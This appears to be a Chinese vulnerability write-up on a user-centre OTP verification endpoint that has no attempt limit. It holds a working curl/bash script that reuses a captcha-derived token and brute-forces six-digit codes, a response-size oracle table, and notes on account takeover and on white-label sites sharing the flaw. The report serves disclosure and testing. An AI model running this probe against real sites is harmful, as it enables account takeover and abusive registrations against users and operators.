# 用户中心验证码校验无尝试次数限制（OTP oracle）

## 端点
```
POST /uc/p/verify/code    # 触发发码，建立待校验状态
POST /uc/p/code/check     # 校验验证码（本缺陷点）
GET  /uc/p/name/judge/register?userName=&countryCode=&geetest=   # 签发 judgeToken
Content-Type: application/x-www-form-urlencoded
```

## 复现
```bash
H='https://www.example.com'      # 目标用户中心
U='probe1@example.com'           # 用保留域假账号，别打真实用户
T='<judgeToken>'                 # 见下「取 token」

# 0) 取 judgeToken：先过一次 GeeTest v4，抓四元组后
python3 - <<'PY'
import json,urllib.parse
gt={"lot_number":"<...>","captcha_output":"<...>","pass_token":"<...>","gen_time":"<10位秒>"}
print("geetest="+urllib.parse.quote(json.dumps(gt,separators=(',',':'))))
PY
curl -sk --noproxy '*' "$H/uc/p/name/judge/register?userName=$U&countryCode=49&geetest=<上一步输出>"
# → {"code":0,"data":{"judgeToken":"<uuid>","exist":false}}

# 1) 建立待校验状态
curl -sk --noproxy '*' -X POST "$H/uc/p/verify/code" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "username=$U&judgeToken=$T&smsType=SMS"
# → 200 / 38B  {"code":0,"msg":"success","data":true}

# 2) 连续错码，观察次数限制/锁定
for i in $(seq 1 42); do
  c=$(printf '%06d' $((RANDOM % 1000000)))
  printf '%s -> ' "$c"
  curl -sk --noproxy '*' -w ' [http=%{http_code} %{size_download}B %{time_total}s]\n' \
    -X POST "$H/uc/p/code/check" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "username=$U&judgeToken=$T&verifyCode=$c"
  sleep 0.7
done
```

## 判据（三态）
| 响应 | 含义 |
|---|---|
| 200 / 58B `{"code":-1,"msg":"Verification of code fails","data":null}` | 进入码比对后的**可区分错误** → oracle |
| 200 / 121B `{"code":-1,"msg":"Verification timed out. Please go back to the previous page and re-enter the information."}` | 该 username 无待校验态 / judgeToken 失效 |
| 429 / 锁定文案 | 存在限速，本条不成立 |

42/42 次 58B、逐字一致、0.26~0.86s、无 429/无锁定/无失效 → 校验层无尝试次数控制。
另测 `verifyCode=1/12/123/12345/1234567/abcdef/000000/123456/888888` 均同一 58B → 无长度/格式校验。

## 影响与边界
- 每次发码后码空间 10^6（若业务为 4 位则 10^4），judgeToken TTL 约 3~5 分钟；
  串行 ~1 req/s 时 6 位空间难以在 TTL 内穷举，**不要夸大成「已接管账号」**。
- 若码为 4 位、或服务端允许并发、或发码接口可无限续期 → 可完成任意邮箱注册 / 账号接管。
- 附加面：发码接口无频控，judgeToken 可跨不同 userName 复用（同一 token 给多个用户名建待校验态）。
- 通用性：该 /uc/p 用户中心（GeeTest v4 + judgeToken 体系）在同厂商白标站点上结构一致，换域名先复核三态。

## 失败常见原因
1. 没做「未发码 username」的阴性对照 → 会把 121B 的 timeout 当成功 / 把 58B 当统一拦截。
2. judgeToken 过期（3~5 分钟）→ 全部 121B，误判为「有限制」。重新取 token。
3. 走系统代理 → TLS EOF 或代理页，回包不可信（curl --noproxy '*'）。
4. 用 JSON 提交：该端点吃 form-urlencoded，JSON 会得到绑定失败类响应（与本缺陷无关）。
5. 只发 2~3 次就下结论：至少 40 次、间隔 ≤1s，并记录时间/体积分布。